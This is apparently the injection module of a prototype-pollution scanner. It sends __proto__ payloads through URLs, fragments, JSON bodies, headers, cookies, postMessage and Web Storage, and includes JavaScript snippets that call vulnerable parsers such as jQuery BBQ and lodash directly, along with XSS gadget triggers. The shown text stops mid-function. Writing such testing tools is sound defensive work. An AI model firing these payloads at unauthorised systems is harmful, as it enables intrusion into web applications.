"""
Injector
--------
Injects prototype pollution payloads into:
  - URL query parameters
  - URL hash/fragment parameters
  - POST JSON bodies
  - HTTP headers
  - Cookies
  - postMessage channels
  - WebSocket frames

After each injection it reads the browser-side oracle (__pp_check())
to determine if Object.prototype was actually polluted.
"""

from __future__ import annotations

import asyncio
import json
import urllib.parse
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

import httpx
from playwright.async_api import BrowserContext, Page, TimeoutError as PlaywrightTimeoutError

from moppscan.payloads.generator import Payload
from moppscan.core.monitor import PageMonitor

# ── Browser script content ────────────────────────────────────────────────────

_SCRIPTS_DIR = Path(__file__).parent.parent / "browser_scripts"

_DETECT_SCRIPT    = (_SCRIPTS_DIR / "detect_pollution.js").read_text()
_GADGET_SCRIPT    = (_SCRIPTS_DIR / "gadget_trigger.js").read_text()


# ── Result dataclass ──────────────────────────────────────────────────────────

@dataclass
class InjectionResult:
    url:             str
    payload:         Payload
    polluted:        bool          = False
    confirmed:       bool          = False   # polluted AND sentinel found
    xss_fired:       bool          = False   # signal: any alert/eval/proof fired
    xss_proof:       bool          = False   # CONFIRMED: tagged proof fired with our canary
    xss_payloads:    list[str]     = field(default_factory=list)
    script_injected: bool          = False
    injected_scripts:list[str]     = field(default_factory=list)
    polluted_keys:   list[str]     = field(default_factory=list)
    gadget_id:       str | None    = None
    gadget_triggered:bool          = False
    waf_blocked:     bool          = False
    waf_name:        str | None    = None
    bypass_used:     str | None    = None
    evidence:        str           = ""
    poc_url:         str           = ""
    impact:          str           = ""
    raw_response:    str           = ""
    error:           str | None    = None
    screenshot:      str           = ""     # path to evidence PNG, if captured
    attacker_reachable: bool       = True   # False for direct component experiments
    reproduction:    str           = "target_input"

    @property
    def severity(self) -> str:
        # Only a tagged proof attributable to our payload earns CRITICAL. A sink
        # signal, script insertion, or direct library trigger is useful research
        # evidence but is not equivalent to executed impact.
        if self.xss_proof and self.attacker_reachable:
            return "CRITICAL"
        if self.confirmed and self.attacker_reachable:
            return "MEDIUM"
        if self.polluted and self.attacker_reachable:
            return "LOW"
        return "INFO"

    @property
    def evidence_level(self) -> str:
        if self.xss_proof and self.attacker_reachable:
            return "confirmed_impact"
        if self.confirmed and self.attacker_reachable:
            return "confirmed_source"
        if self.xss_proof:
            return "component_impact"
        if self.confirmed:
            return "component_source"
        if self.gadget_triggered or self.script_injected or self.xss_fired:
            return "signal"
        if self.polluted:
            return "candidate"
        return "none"


# ── Injector ──────────────────────────────────────────────────────────────────

class PPInjector:
    """
    Manages all payload injection and result collection.
    Requires a live Playwright BrowserContext.
    """

    def __init__(
        self,
        context:          BrowserContext,
        timeout:          int   = 15_000,
        wait_after:       float = 1.5,
        test_gadgets:     bool  = True,
        concurrency:      int   = 3,
        wait_until:       str   = "domcontentloaded",
        screenshot_dir:   str | None = None,
    ) -> None:
        self._ctx          = context
        self._timeout      = timeout
        self._wait_after   = wait_after
        # "networkidle" hangs on heavy SPAs (constant background traffic); default
        # to "domcontentloaded" and rely on the wait_after settle for JS to run.
        self._wait_until   = wait_until
        self._test_gadgets = test_gadgets
        self._sem          = asyncio.Semaphore(concurrency)
        self._screenshot_dir = screenshot_dir

    # ── Oracle installation ────────────────────────────────────────────────────

    async def _install_oracle(
        self, page: Page, canary_key: str, canary_value: str
    ) -> None:
        """
        Install the pollution oracle before any page script runs.

        A tiny prelude publishes the per-payload canary, then the detection
        script reads it. This replaces the old fragile `pp_placeholder` string
        substitution (which corrupted payloads whose value contained the
        placeholder substring). Pass canary_key="" for value-scan-only flows.
        """
        from moppscan.core.util import install_oracle
        await install_oracle(page, canary_key, canary_value)

    async def _capture_screenshot(self, page: Page, result: InjectionResult) -> None:
        """Save a full-page PNG when a gadget proof or XSS signal fires."""
        if not self._screenshot_dir:
            return
        if not (result.xss_proof or result.gadget_triggered or result.xss_fired):
            return
        try:
            from uuid import uuid4
            dest = Path(self._screenshot_dir)
            dest.mkdir(parents=True, exist_ok=True)
            tag = result.gadget_id or result.payload.notation or "pp"
            path = dest / f"{tag}_{uuid4().hex[:8]}.png"
            await page.screenshot(path=str(path), full_page=True)
            result.screenshot = str(path)
        except Exception:
            pass

    # ── Public API ─────────────────────────────────────────────────────────────

    async def inject_all(
        self,
        base_url: str,
        payloads: list[Payload],
    ) -> list[InjectionResult]:
        """Run all payloads against base_url concurrently (bounded by semaphore)."""
        tasks = [self._run(base_url, p) for p in payloads]
        results_nested = await asyncio.gather(*tasks, return_exceptions=True)

        out: list[InjectionResult] = []
        for r in results_nested:
            if isinstance(r, InjectionResult):
                out.append(r)
        return out

    async def inject_query(self, base_url: str, payload: Payload) -> InjectionResult:
        return await self._inject_browser(base_url, payload)

    async def inject_post_json(self, base_url: str, payload: Payload, sentinel: str) -> InjectionResult:
        return await self._inject_post_json(base_url, payload, sentinel)

    async def inject_header(self, base_url: str, payload: Payload, sentinel: str) -> InjectionResult:
        return await self._inject_header(base_url, payload, sentinel)

    async def inject_cookie(self, base_url: str, payload: Payload, sentinel: str) -> InjectionResult:
        return await self._inject_cookie(base_url, payload, sentinel)

    async def probe_postmessage(self, base_url: str, sentinel: str) -> InjectionResult:
        return await self._probe_postmessage(base_url, sentinel)

    # ── Routing ──────────────────────────────────────────────────────────────

    async def _run(self, base_url: str, payload: Payload) -> InjectionResult:
        async with self._sem:
            try:
                match payload.vector:
                    case "query":
                        return await self._inject_browser(base_url, payload)
                    case "hash":
                        # Use the full multi-strategy hash injector
                        r = await self._inject_hash_strategy(base_url, payload, "direct")
                        if r and r.confirmed:
                            return r
                        r2 = await self._inject_hash_strategy(base_url, payload, "js_assign")
                        if r2 and r2.confirmed:
                            return r2
                        # Return whichever found pollution, or the last result
                        return r2 or r or InjectionResult(url=base_url, payload=payload)
                    case "post_json":
                        return await self._inject_post_json(base_url, payload, payload.value)
                    case "header":
                        return await self._inject_header(base_url, payload, payload.value)
                    case "cookie":
                        return await self._inject_cookie(base_url, payload, payload.value)
                    case "postmessage":
                        return await self._probe_postmessage(base_url, payload.value)
                    case "websocket" | "path":
                        # These vectors require dedicated out-of-band tooling;
                        # skip silently rather than injecting as a query param.
                        return InjectionResult(url=base_url, payload=payload)
                    case _:
                        return await self._inject_browser(base_url, payload)
            except Exception as exc:
                return InjectionResult(
                    url=base_url, payload=payload, error=str(exc)
                )

    # ── Browser-based injection (query / hash) ────────────────────────────────

    async def _inject_browser(self, base_url: str, payload: Payload) -> InjectionResult:
        """Navigate to a URL with PP payload and check the oracle."""
        injected_url = self._build_url(base_url, payload)
        page = await self._ctx.new_page()

        result = InjectionResult(
            url=injected_url,
            payload=payload,
            poc_url=injected_url,
        )

        try:
            # Inject oracle BEFORE page scripts run, carrying this payload's canary.
            await self._install_oracle(
                page, payload.canary_key, payload.canary_value or payload.value
            )

            # Tolerate a slow/never-idle SPA: on a navigation timeout the page has
            # usually loaded and run its scripts, so still read the oracle below
            # rather than discarding the result as an error.
            try:
                response = await page.goto(
                    injected_url,
                    timeout=self._timeout,
                    wait_until=self._wait_until,
                )
            except PlaywrightTimeoutError:
                response = None

            if response:
                status = response.status
                if status in (403, 406, 429, 503):
                    result.waf_blocked = True
                    result.waf_name    = self._detect_waf_from_headers(dict(response.headers))
                    return result

            await asyncio.sleep(self._wait_after)

            # Read oracle
            oracle: dict[str, Any] = await page.evaluate("() => window.__pp_check ? window.__pp_check() : {}")

            result.polluted         = oracle.get("polluted", False)
            result.confirmed        = oracle.get("confirmed", False)
            result.xss_fired        = oracle.get("xss_fired", False)
            result.xss_proof        = oracle.get("xss_proof", False)
            result.xss_payloads     = oracle.get("xss_payloads", [])
            result.script_injected  = oracle.get("script_injected", False)
            result.injected_scripts = oracle.get("injected_scripts", [])
            result.polluted_keys    = oracle.get("polluted_keys", [])

            if result.confirmed:
                result.evidence = (
                    f"Object.prototype polluted (canary confirmed). "
                    f"Keys: {result.polluted_keys}"
                )
                result.impact = "Prototype Pollution confirmed"
            elif result.polluted:
                result.evidence = (
                    f"Object.prototype changed (unconfirmed signal). "
                    f"Keys: {result.polluted_keys}"
                )
                result.impact = "Possible prototype pollution"

            if result.xss_proof:
                # A tagged proof firing is itself proof the prototype was polluted.
                result.confirmed = result.polluted = True
                result.impact = "XSS via Prototype Pollution gadget (proof confirmed)"

            # For gadget (XSS) payloads, actively invoke the target library so it
            # reads the property we just polluted — even if the page didn't trigger
            # it on its own. Re-read the oracle for an attributable proof.
            if self._test_gadgets and payload.gadget_id and payload.is_xss and not result.xss_proof:
                gadget_result = await self._trigger_gadget(
                    page, payload.gadget_id, payload.canary_value or payload.value
                )
                result.gadget_id = payload.gadget_id
                result.gadget_triggered = bool(gadget_result.get("triggered"))
                if gadget_result.get("xss_proof"):
                    result.xss_proof = result.xss_fired = True
                    result.confirmed = result.polluted = True
                    result.impact = f"XSS/Code Execution via {payload.gadget_id} gadget"
                elif result.gadget_triggered:
                    result.impact = f"Controlled gadget flow via {payload.gadget_id}; execution not proven"

            await self._capture_screenshot(page, result)

        except Exception as exc:
            result.error = str(exc)

        finally:
            await page.close()

        return result

    # ── POST JSON injection ───────────────────────────────────────────────────

    async def _inject_post_json(
        self, url: str, payload: Payload, sentinel: str
    ) -> InjectionResult:
        """Test server-side PP via JSON POST body."""
        result = InjectionResult(url=url, payload=payload)

        bodies = [
            {"__proto__": {sentinel: sentinel}},
            {"constructor": {"prototype": {sentinel: sentinel}}},
            {"__proto__": {"polluted": "true", sentinel: sentinel}},
        ]

        for body in bodies:
            try:
                async with httpx.AsyncClient(verify=True, follow_redirects=True, timeout=10.0) as client:
                    resp = await client.post(
                        url,
                        json=body,
                        headers={"Content-Type": "application/json"},
                    )
                    result.raw_response = resp.text[:2000]

                    if resp.status_code in (403, 406):
                        result.waf_blocked = True
                        continue

                    # Heuristic: does the server reflect the sentinel back?
                    if sentinel in resp.text:
                        result.polluted  = True
                        result.confirmed = True
                        result.evidence  = f"Server reflected sentinel '{sentinel}' in response body"
                        result.impact    = "Potential server-side prototype pollution (SSPP)"
                        result.poc_url   = url
                        break

            except Exception as exc:
                result.error = str(exc)

        return result

    # ── Header injection ──────────────────────────────────────────────────────

    async def _inject_header(
        self, url: str, payload: Payload, sentinel: str
    ) -> InjectionResult:
        """Test PP via custom HTTP headers."""
        result = InjectionResult(url=url, payload=payload)

        test_headers = [
            {f"X-PP-{sentinel}": f"__proto__[{sentinel}]={sentinel}"},
            {"X-Custom-Config": f"__proto__[{sentinel}]={sentinel}"},
            {"X-Forwarded-Config": "__proto__[admin]=true"},
        ]

        for headers in test_headers:
            try:
                async with httpx.AsyncClient(verify=True, follow_redirects=True, timeout=10.0) as client:
                    resp = await client.get(url, headers=headers)
                    if sentinel in resp.text:
                        result.polluted  = True
                        result.confirmed = True
                        result.evidence  = "Server reflected sentinel via header injection"
                        result.impact    = "Header-based server-side prototype pollution"
                        break
            except Exception as exc:
                result.error = str(exc)

        return result

    # ── Cookie injection ──────────────────────────────────────────────────────

    async def _inject_cookie(
        self, base_url: str, payload: Payload, sentinel: str
    ) -> InjectionResult:
        """Test PP via cookie-based injection."""
        page = await self._ctx.new_page()
        result = InjectionResult(url=base_url, payload=payload)

        try:
            await self._install_oracle(page, "", sentinel)

            # Set cookie with PP payload
            from moppscan.core.util import cookie_domain
            await self._ctx.add_cookies([{
                "name":   f"__proto__[{sentinel}]",
                "value":  sentinel,
                "domain": cookie_domain(base_url),
                "path":   "/",
            }])

            await page.goto(base_url, timeout=self._timeout, wait_until=self._wait_until)
            await asyncio.sleep(self._wait_after)

            oracle = await page.evaluate("() => window.__pp_check ? window.__pp_check() : {}")
            result.polluted  = oracle.get("polluted", False)
            result.confirmed = oracle.get("confirmed", False)

            if result.polluted:
                result.evidence = "Object.prototype polluted via cookie injection"
                result.impact   = "Cookie-based prototype pollution"

        except Exception as exc:
            result.error = str(exc)
        finally:
            await page.close()

        return result

    # ── postMessage probe ─────────────────────────────────────────────────────

    async def _probe_postmessage(self, base_url: str, sentinel: str) -> InjectionResult:
        """Send postMessage PP payload and check if page handler deep-merges it."""
        page = await self._ctx.new_page()

        payload_dummy = Payload(
            param=f"__proto__[{sentinel}]",
            value=sentinel,
            vector="postmessage",
            notation="dot_proto",
        )
        result = InjectionResult(url=base_url, payload=payload_dummy)

        try:
            await self._install_oracle(page, "", sentinel)

            await page.goto(base_url, timeout=self._timeout, wait_until=self._wait_until)

            # Inject postMessage PP payload
            await page.evaluate(f"""
                () => {{
                    const payload = {{"__proto__": {{"{sentinel}": "{sentinel}"}}}};
                    window.postMessage(payload, '*');
                    // Also try with JSON string
                    window.postMessage(JSON.stringify(payload), '*');
                }}
            """)

            await asyncio.sleep(self._wait_after)

            oracle = await page.evaluate("() => window.__pp_check ? window.__pp_check() : {}")
            result.polluted  = oracle.get("polluted", False)
            result.confirmed = oracle.get("confirmed", False)

            if result.polluted:
                result.evidence = "Object.prototype polluted via postMessage injection"
                result.impact   = "postMessage-based prototype pollution"

        except Exception as exc:
            result.error = str(exc)
        finally:
            await page.close()

        return result

    # ── localStorage / sessionStorage injection ───────────────────────────────

    async def inject_web_storage(self, base_url: str, sentinel: str) -> InjectionResult:
        """
        DOM Invader technique: inject PP payload via Web Storage.
        Some apps read localStorage/sessionStorage into objects and deep-merge them,
        polluting Object.prototype. Pollution also persists across browser sessions.
        """
        from moppscan.payloads.generator import Payload as _Payload

        payload_dummy = _Payload(
            param=f"__proto__[{sentinel}]",
            value=sentinel,
            vector="web_storage",
            notation="bracket_proto",
            description="Web Storage prototype pollution — persists across sessions",
        )
        page = await self._ctx.new_page()
        result = InjectionResult(url=base_url, payload=payload_dummy)

        try:
            # Inject detection oracle
            await self._install_oracle(page, "", sentinel)

            # First navigate to establish origin context
            await page.goto(base_url, timeout=self._timeout, wait_until="domcontentloaded")

            # Inject PP payloads into localStorage and sessionStorage
            await page.evaluate(f"""
                () => {{
                    const sentinel = '{sentinel}';
                    // Direct __proto__ key in storage
                    try {{ localStorage.setItem('__proto__[' + sentinel + ']', sentinel); }} catch(e) {{}}
                    try {{ sessionStorage.setItem('__proto__[' + sentinel + ']', sentinel); }} catch(e) {{}}

                    // JSON-stringified PP payload stored under config key
                    const ppPayload = JSON.stringify({{"__proto__": {{[sentinel]: sentinel}}}});
                    try {{ localStorage.setItem('config', ppPayload); }} catch(e) {{}}
                    try {{ localStorage.setItem('settings', ppPayload); }} catch(e) {{}}
                    try {{ localStorage.setItem('user', ppPayload); }} catch(e) {{}}
                    try {{ localStorage.setItem('prefs', ppPayload); }} catch(e) {{}}

                    // Also try constructor chain
                    const ppCtor = JSON.stringify({{"constructor": {{"prototype": {{[sentinel]: sentinel}}}}}});
                    try {{ localStorage.setItem('data', ppCtor); }} catch(e) {{}}
                }}
            """)

            # Now reload the page so the app reads the poisoned storage
            await page.reload(timeout=self._timeout, wait_until=self._wait_until)
            await asyncio.sleep(self._wait_after)

            oracle = await page.evaluate("() => window.__pp_check ? window.__pp_check() : {}")
            result.polluted  = oracle.get("polluted", False)
            result.confirmed = oracle.get("confirmed", False)
            result.xss_fired = oracle.get("xss_fired", False)

            if result.polluted:
                result.evidence = (
                    "Object.prototype polluted via Web Storage injection. "
                    "Polluted keys: " + str(oracle.get("polluted_keys", []))
                )
                result.impact = "Web Storage-based prototype pollution (persists across sessions)"

            # Clean up storage to avoid false positives in subsequent tests
            await page.evaluate("() => { try { localStorage.clear(); sessionStorage.clear(); } catch(e) {} }")

        except Exception as exc:
            result.error = str(exc)
        finally:
            await page.close()

        return result

    # ── postMessage auto-fuzzer ───────────────────────────────────────────────

    async def probe_postmessage_autofuzz(self, base_url: str, sentinel: str) -> list[InjectionResult]:
        """
        AutoVader technique: auto-fuzz postMessage handlers.
        Sends multiple message shapes to discover which ones trigger PP:
          - Plain JSON object with __proto__
          - JSON string with __proto__
          - Nested: {type: 'init', data: {__proto__: {...}}}
          - Common message bus shapes: {action, payload, event, cmd, message}
        """
        from moppscan.payloads.generator import Payload as _Payload

        results: list[InjectionResult] = []
        page = await self._ctx.new_page()

        try:
            await self._install_oracle(page, "", sentinel)
            await page.goto(base_url, timeout=self._timeout, wait_until=self._wait_until)

            # Collect all message event listeners registered on the page
            await page.evaluate("""
                () => {
                    let count = 0;
                    const orig = window.addEventListener;
                    window.__pp_msg_listeners = [];
                    window.addEventListener = function(type, fn, ...args) {
                        if (type === 'message') {
                            count++;
                            window.__pp_msg_listeners.push(fn.toString().slice(0, 200));
                        }
                        return orig.call(window, type, fn, ...args);
                    };
                    return count;
                }
            """)

            # Message shapes to fuzz. Objects are passed to postMessage as-is;
            # the final entry is a JSON *string* for handlers that JSON.parse the
            # message. Each is sent via an evaluate() argument — never interpolated
            # into JS source — so payload contents can't break the script.
            pp_inner = {sentinel: sentinel}
            pp_proto = {"__proto__": pp_inner}
            pp_shapes: list = [
                pp_proto,
                {"constructor": {"prototype": pp_inner}},
                {"type": "init", "data": pp_proto},
                {"action": "update", "payload": pp_proto},
                {"event": "config", "config": pp_proto},
                {"cmd": "merge", "options": pp_proto},
                {"message": "settings", "__proto__": pp_inner},
                json.dumps(pp_proto),  # JSON-string variant
            ]

            for shape in pp_shapes:
                try:
                    # Reset oracle state between shapes
                    await page.evaluate(
                        "() => { if(window.__pp_results) { "
                        "window.__pp_results.polluted = false; "
                        "window.__pp_results.confirmed = false; "
                        "window.__pp_results.canary_hit = false; "
                        "window.__pp_results.polluted_keys = []; "
                        "} }"
                    )

                    # Send the message (object or string) as an argument
                    await page.evaluate("(msg) => window.postMessage(msg, '*')", shape)

                    await asyncio.sleep(0.5)

                    oracle = await page.evaluate(
                        "() => window.__pp_check ? window.__pp_check() : {}"
                    )

                    if oracle.get("polluted"):
                        shape_str = str(shape)
                        dummy = _Payload(
                            param=f"postMessage: {shape_str[:60]}",
                            value=sentinel,
                            vector="postmessage",
                            notation="json_body",
                            canary_value=sentinel,
                            description="postMessage autofuzz — shape triggered PP",
                        )
                        r = InjectionResult(
                            url=base_url,
                            payload=dummy,
                            polluted=True,
                            confirmed=oracle.get("confirmed", False),
                            polluted_keys=oracle.get("polluted_keys", []),
                            evidence=f"postMessage shape triggered PP: {shape_str[:100]}",
                            impact="postMessage-based prototype pollution",
                            poc_url=base_url,
                        )
                        results.append(r)
                except Exception:
                    pass

        except Exception:
            pass
        finally:
            await page.close()

        return results

    # ── Gadget trigger ────────────────────────────────────────────────────────

    async def _trigger_gadget(
        self, page: Page, gadget_id: str, sentinel: str
    ) -> dict[str, Any]:
        """
        Actively invoke the target library so it reads the polluted property, then
        wait for async gadgets (script load / img onerror) and re-read the oracle
        for an attributable proof. gadget_id is the library id (e.g. 'jquery').
        """
        try:
            await page.evaluate(
                "(p) => { window.__pp_gadget_params = p; }",
                {"gadgetId": gadget_id, "sentinelValue": sentinel},
            )
            result = await page.evaluate(_GADGET_SCRIPT)
            # Give async gadgets a moment, then re-read the authoritative oracle.
            await asyncio.sleep(1.0)
            oracle = await page.evaluate("() => window.__pp_check ? window.__pp_check() : {}")
            out = result if isinstance(result, dict) else {}
            out["xss_proof"] = bool(oracle.get("xss_proof"))
            out["triggered"] = bool(out.get("xss_proof") or oracle.get("script_injected"))
            return out
        except Exception:
            return {}

    # ── Dedicated hash injection (multi-strategy) ─────────────────────────────

    async def inject_hash_all_strategies(
        self, base_url: str, payloads: list[Payload]
    ) -> list[InjectionResult]:
        """
        Hash/fragment injection with all three strategies:
          Strategy A: Direct navigation to URL#payload
          Strategy B: Load page clean → set location.hash via JS → wait for hashchange
          Strategy C: Load page clean → dispatch synthetic hashchange event with payload
        Each strategy targets different hash router implementations.
        """
        results: list[InjectionResult] = []

        for payload in payloads:
            if payload.vector not in ("hash", "both"):
                continue

            for strategy in ("direct", "js_assign", "synthetic_event"):
                r = await self._inject_hash_strategy(base_url, payload, strategy)
                if r:
                    results.append(r)
                    if r.confirmed:
                        break  # Found it — skip remaining strategies for this payload

        return results

    async def _inject_hash_strategy(
        self, base_url: str, payload: Payload, strategy: str
    ) -> InjectionResult | None:
        """Single hash injection strategy."""
        page = await self._ctx.new_page()
        result = InjectionResult(url=base_url, payload=payload)

        try:
            await self._install_oracle(page, payload.canary_key, payload.canary_value or payload.value)

            # Build raw (unencoded) fragment — hash parsers expect literal [] not %5B%5D
            raw_frag = self._build_raw_fragment(payload)

            if strategy == "direct":
                # Navigate directly with fragment in URL
                target_url = self._build_hash_url(base_url, raw_frag)
                result.poc_url = target_url
                response = await page.goto(
                    target_url, timeout=self._timeout, wait_until="domcontentloaded"
                )
                if response and response.status in (403, 406, 429):
                    result.waf_blocked = True
                    return result
                # Extra wait for hash-router DOMReady handlers
                await asyncio.sleep(self._wait_after + 0.5)

            elif strategy == "js_assign":
                # Navigate clean, then assign location.hash via JS
                await page.goto(base_url, timeout=self._timeout, wait_until=self._wait_until)
                # Pass the fragment as an argument — never interpolate into the JS
                # source (a single quote in the payload would break the script).
                await page.evaluate("(frag) => { window.location.hash = frag; }", raw_frag)
                # Wait for hashchange event to fire and be processed
                await asyncio.sleep(self._wait_after + 1.0)

            elif strategy == "synthetic_event":
                # Navigate clean, then dispatch both popstate and hashchange
                await page.goto(base_url, timeout=self._timeout, wait_until=self._wait_until)
                await page.evaluate("""
                    (frag) => {
                        // Directly mutate location hash without navigation
                        const oldHash = window.location.hash;
                        history.replaceState(null, '', '#' + frag);

                        // Fire hashchange manually (some SPAs listen on this)
                        const ev = new HashChangeEvent('hashchange', {
                            oldURL: window.location.href.replace(/#.*/, '') + oldHash,
                            newURL: window.location.href
                        });
                        window.dispatchEvent(ev);

                        // Also fire popstate (React Router, Vue Router, etc.)
                        window.dispatchEvent(new PopStateEvent('popstate', { state: null }));
                    }
                """, raw_frag)
                await asyncio.sleep(self._wait_after + 1.0)

            # ── Oracle check ──────────────────────────────────────────────────
            oracle = await page.evaluate(
                "() => window.__pp_check ? window.__pp_check() : {}"
            )
            result.polluted         = oracle.get("polluted", False)
            result.confirmed        = oracle.get("confirmed", False)
            result.xss_fired        = oracle.get("xss_fired", False)
            result.xss_proof        = oracle.get("xss_proof", False)
            result.xss_payloads     = oracle.get("xss_payloads", [])
            result.polluted_keys    = oracle.get("polluted_keys", [])
            result.script_injected  = oracle.get("script_injected", False)
            result.injected_scripts = oracle.get("injected_scripts", [])

            if result.polluted:
                result.evidence = (
                    f"Hash injection via strategy '{strategy}' polluted Object.prototype. "
                    f"Fragment: #{raw_frag}  Keys: {result.polluted_keys}"
                )
                result.impact  = "Hash-based prototype pollution"
                result.poc_url = self._build_hash_url(base_url, raw_frag)

            if result.polluted and self._test_gadgets and payload.gadget_id:
                gr = await self._trigger_gadget(page, payload.gadget_id, payload.value)
                result.gadget_triggered = gr.get("triggered", False)
                result.gadget_id = payload.gadget_id
                if gr.get("xss_proof") or result.gadget_triggered:
                    result.xss_proof = bool(gr.get("xss_proof"))
                    result.xss_fired = result.xss_fired or result.xss_proof

            await self._capture_screenshot(page, result)

        except Exception as exc:
            result.error = str(exc)
        finally:
            await page.close()

        return result

    # ── Hash format builder ────────────────────────────────────────────────────

    @staticmethod
    def _build_raw_fragment(payload: Payload) -> str:
        """
        Build a hash fragment WITHOUT percent-encoding brackets.
        jQuery BBQ, purl, arg.js etc. parse `#__proto__[key]=val`
        and break if they receive `#__proto__%5Bkey%5D=val`.
        """
        param = payload.param.lstrip("#")
        # Only percent-encode characters that MUST be encoded in fragments
        # (space, #, %) — leave [, ], =, & as literals
        safe_chars = "[].,=&!@$'()*+;:@-._~"
        encoded_param  = urllib.parse.quote(param,  safe=safe_chars)
        encoded_value  = urllib.parse.quote(payload.value, safe=safe_chars)
        return f"{encoded_param}={encoded_value}"

    @staticmethod
    def _build_hash_url(base_url: str, raw_fragment: str) -> str:
        """Append raw fragment to URL, stripping any existing fragment."""
        base = base_url.split("#")[0]
        return f"{base}#{raw_fragment}"

    @staticmethod
    def _generate_hash_variants(sentinel: str) -> list[str]:
        """
        All hash payload variants that different parsers understand.
        Returns list of raw fragment strings (no leading #).
        """
        return [
            # jQuery BBQ / jquery-deparam
            f"__proto__[{sentinel}]={sentinel}",
            f"constructor[prototype][{sentinel}]={sentinel}",
            # Dot notation (backbone-qp)
            f"__proto__.{sentinel}={sentinel}",
            f"constructor.prototype.{sentinel}={sentinel}",
            # Router prefix variations
            f"/{sentinel}?__proto__[{sentinel}]={sentinel}",
            f"!/__proto__[{sentinel}]={sentinel}",
            f"/?__proto__[{sentinel}]={sentinel}",
            # Mixed: query-string style after hash
            f"__proto__[{sentinel}]={sentinel}&constructor[prototype][{sentinel}]={sentinel}",
            # Recursive bypass in hash
            f"__pro__proto__to__[{sentinel}]={sentinel}",
        ]

    # ── Active library exploitation ───────────────────────────────────────────

    # Maps pp_source library IDs to JS snippets that directly invoke the
    # vulnerable parser function. This forces the PP code path regardless of
    # whether the page's own code ever calls it.
    _LIBRARY_EXPLOIT_JS: dict[str, str] = {
        "jquery-bbq": """
            (function(sentinel) {
                // jQuery BBQ: $.deparam is the vulnerable sink — call it directly
                if (typeof jQuery === 'undefined') return false;
                var deparam = jQuery.deparam || (jQuery.bbq && jQuery.bbq.deparam);
                if (!deparam) return false;
                try { deparam('__proto__[pptest]=' + sentinel); } catch(e) {}
                // Also try $.deparam.fragment (another BBQ entry point)
                try {
                    if (jQuery.deparam && jQuery.deparam.fragment)
                        jQuery.deparam.fragment('__proto__[pptest]=' + sentinel);
                } catch(e) {}
                return true;
            })('{sentinel}')
        """,
        "jquery-deparam": """
            (function(sentinel) {
                if (typeof jQuery === 'undefined' || !jQuery.deparam) return false;
                try { jQuery.deparam('__proto__[pptest]=' + sentinel); } catch(e) {}
                return true;
            })('{sentinel}')
        """,
        "jquery-parseparam": """
            (function(sentinel) {
                if (typeof jQuery === 'undefined') return false;
                var fn = jQuery.parseParam || (jQuery.fn && jQuery.fn.parseParam);
                if (!fn) return false;
                try { fn('__proto__[pptest]=' + sentinel); } catch(e) {}
                return true;
            })('{sentinel}')
        """,
        "backbone-query-parameters": """
            (function(sentinel) {
                if (typeof Backbone === 'undefined' || !Backbone.Router) return false;
                try {
                    var r = new Backbone.Router();
                    if (r._extractParameters) r._extractParameters(null, '__proto__[pptest]=' + sentinel);
                    if (Backbone.Utils && Backbone.Utils.deparam)
                        Backbone.Utils.deparam('__proto__[pptest]=' + sentinel);
                } catch(e) {}
                return true;
            })('{sentinel}')
        """,
        "lodash": """
            (function(sentinel) {
                if (typeof _ === 'undefined') return false;
                var src = {}; src['__proto__'] = {}; src['__proto__']['pptest'] = sentinel;
                try { _.merge({}, src); } catch(e) {}
                try { _.defaultsDeep({}, src); } catch(e) {}
                return true;
            })('{sentinel}')
        """,
        "arg.js": """
            (function(sentinel) {
                if (typeof Arg === 'undefined') return false;
                try { Arg.parse('__proto__[pptest]=' + sentinel); } catch(e) {}
                return true;
            })('{sentinel}')
        """,
        "purl": """
            (function(sentinel) {
                var fn = (typeof purl !== 'undefined') ? purl
                       : (typeof jQuery !== 'undefined' && jQuery.url) ? jQuery.url
                       : null;
                if (!fn) return false;
                try { fn('http://x.com/?__proto__[pptest]=' + sentinel); } catch(e) {}
                try { fn('http://x.com/#__proto__[pptest]=' + sentinel); } catch(e) {}
                return true;
            })('{sentinel}')
        """,
        "davis-js": """
            (function(sentinel) {
                if (typeof Davis === 'undefined' || !Davis.Request) return false;
                try {
                    var r = new Davis.Request('/?__proto__[pptest]=' + sentinel);
                    if (r && r.params) r.params();
                } catch(e) {}
                return true;
            })('{sentinel}')
        """,
    }

    async def probe_library_direct(
        self, base_url: str, library_ids: list[str], sentinel: str
    ) -> list[InjectionResult]:
        """
        Active library exploitation: directly invoke the vulnerable parser function
        in the page's own JS context. Confirms PP even when the page never calls the
        parser itself (e.g. jQuery BBQ loaded but hash-change handler absent).

        Complements passive injection — use after confirming library presence.
        """
        results: list[InjectionResult] = []

        for lib_id in library_ids:
            js_template = self._LIBRARY_EXPLOIT_JS.get(lib_id)
            if not js_template:
                continue

            page = await self._ctx.new_page()
            try:
                await self._install_oracle(page, "", sentinel)
                await page.goto(base_url, timeout=self._timeout, wait_until=self._wait_until)

                # Inject the exploit JS directly into the live page context
                js_code = js_template.replace("{sentinel}", sentinel)
                invoked = await page.evaluate(f"() => {{ {js_code} }}")

                await asyncio.sleep(self._wait_after)

                oracle = await page.evaluate(
                    "() => window.__pp_check ? window.__pp_check() : {}"
                )

                from moppscan.payloads.generator import Payload as _Payload
                dummy = _Payload(
                    param="__proto__[pptest]",
                    value=sentinel,
                    vector="active_lib",
                    notation="bracket_proto",
                    source_id=lib_id,
                    description=f"Active exploitation of {lib_id} — direct parser call",
                )
                r = InjectionResult(
                    url=base_url,
                    payload=dummy,
                    polluted=oracle.get("polluted", False),
                    confirmed=oracle.get("confirmed", False),
                    xss_fired=oracle.get("xss_fired", False),
                    polluted_keys=oracle.get("polluted_keys", []),
                    evidence=(
                        f"Direct call to {lib_id} vulnerable parser with __proto__[pptest]={sentinel}. "
                        f"Library invoked: {invoked}. "
                        f"Polluted keys: {oracle.get('polluted_keys', [])}"
                    ) if oracle.get("polluted") else "",
                    impact=f"Confirmed PP via {lib_id} vulnerable parser" if oracle.get("polluted") else "",
                    poc_url=base_url,
                    attacker_reachable=False,
                    reproduction="direct_component",
                )
                results.append(r)

                if r.confirmed:
                    # PP confirmed — also try gadgets if enabled
                    if self._test_gadgets:
                        gr = await self._trigger_gadget(page, lib_id, sentinel)
                        r.gadget_triggered = gr.get("triggered", False)
                        r.gadget_id = lib_id
                        r.xss_proof = bool(gr.get("xss_proof"))
                        r.xss_fired = r.xss_fired or r.xss_proof
                        if r.xss_proof:
                            r.impact = f"Direct component gadget execution via {lib_id}"
                        elif r.gadget_triggered:
                            r.impact = f"Direct component gadget flow via {lib_id}; execution not proven"

            except Exception as exc:
